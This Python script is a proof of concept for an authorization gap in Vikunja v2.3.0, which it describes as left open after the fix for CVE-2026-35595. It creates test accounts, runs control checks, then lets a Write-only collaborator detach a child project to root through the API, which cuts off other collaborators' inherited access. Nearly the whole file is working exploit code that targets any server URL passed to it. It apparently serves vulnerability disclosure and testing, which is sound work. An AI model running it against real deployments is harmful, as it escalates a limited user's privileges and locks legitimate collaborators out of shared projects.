#!/usr/bin/env python3
# Vikunja v2.3.0: CVE-2026-35595 fix leaves detach-to-root (parent_project_id=0) ungated.
# A Write-only collaborator can pull a project out of its parent and thereby revoke all
# inherited access of other collaborators (an Admin-level effect).
import json, sys, time, random, string, urllib.request, urllib.error

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3456").rstrip("/") + "/api/v1"
SFX = "".join(random.choices(string.ascii_lowercase, k=8))
PW = "Passw0rd!123"

def req(m, p, d=None, t=None):
    for i in range(8):
        st, b = _req(m, p, d, t)
        if st != 429: return st, b
        time.sleep(10)
    return st, b

def _req(m, p, d=None, t=None):
    h = {"Content-Type": "application/json"}
    if t: h["Authorization"] = "Bearer " + t
    r = urllib.request.Request(BASE + p, method=m, headers=h,
                               data=json.dumps(d).encode() if d is not None else None)
    try:
        with urllib.request.urlopen(r, timeout=30) as x:
            b = x.read(); return x.status, (json.loads(b) if b else None)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")

def fail(msg):
    print("FAIL:", msg); sys.exit(1)

def mkuser(n):
    u = n + SFX
    s, b = req("POST", "/register", {"username": u, "email": u + "@example.com", "password": PW})
    if s not in (200, 201): fail(f"register {u}: {s} {b}")
    s, b = req("POST", "/login", {"username": u, "password": PW})
    if s != 200: fail(f"login {u}: {s} {b}")
    return u, b["token"]

try:
    vu, vt = mkuser("victim")
    au, at = mkuser("attacker")
    cu, ct = mkuser("colleague")

    s, b = req("PUT", "/projects", {"title": "Team Parent"}, vt)
    if s not in (200, 201): fail(f"create parent {s} {b}")
    P = b["id"]
    s, b = req("PUT", "/projects", {"title": "Team Child", "parent_project_id": P}, vt)
    if s not in (200, 201): fail(f"create child {s} {b}")
    C = b["id"]
    for u in (au, cu):
        s, b = req("PUT", f"/projects/{P}/users", {"username": u, "permission": 1}, vt)  # Write
        if s not in (200, 201): fail(f"share with {u}: {s} {b}")
    s, b = req("PUT", "/projects", {"title": "Attacker Root"}, at)
    if s not in (200, 201): fail(f"attacker root {s} {b}")
    A = b["id"]

    # Preconditions
    s, b = req("GET", f"/projects/{C}", None, ct)
    if s != 200: fail(f"colleague should read child before attack: {s}")
    s, b = req("POST", f"/projects/{C}", {"title": "Team Child", "parent_project_id": P}, at)
    if s != 200: fail(f"attacker should have inherited Write on child (rename): {s} {b}")

    # Controls: Admin-only actions are denied to the Write user
    s, _ = req("DELETE", f"/projects/{C}", None, at)
    if s != 403: fail(f"control: attacker delete child expected 403, got {s}")
    s, _ = req("DELETE", f"/projects/{P}/users/{cu}", None, at)
    if s != 403: fail(f"control: attacker remove colleague share expected 403, got {s}")
    s, _ = req("POST", f"/projects/{C}", {"title": "Team Child", "parent_project_id": A}, at)
    if s != 403: fail(f"control: reparent under attacker root expected 403 (CVE fix), got {s}")
    print(f"[control] Write user: delete child=403, remove share=403, reparent to own root=403")

    # Gap: detach-to-root with Write only
    s, b = req("POST", f"/projects/{C}", {"title": "Team Child", "parent_project_id": 0}, at)
    if s != 200: fail(f"detach expected 200, got {s} {b}")
    print(f"[gap] attacker (Write only) detached project {C} from parent {P}: HTTP {s}")

    s, b = req("GET", f"/projects/{C}", None, vt)
    if s != 200 or b.get("parent_project_id") != 0: fail(f"victim view: {s} {b}")
    s, b = req("GET", f"/projects/{C}", None, ct)
    if s != 403: fail(f"colleague access to child expected 403 after detach, got {s}")
    print(f"[gap] child parent_project_id now 0; colleague access to child: HTTP {s} (was 200); "
          f"colleague's share on parent untouched")
    print("PROOF: OK")
    sys.exit(0)
except SystemExit:
    raise
except Exception as e:
    fail(repr(e))
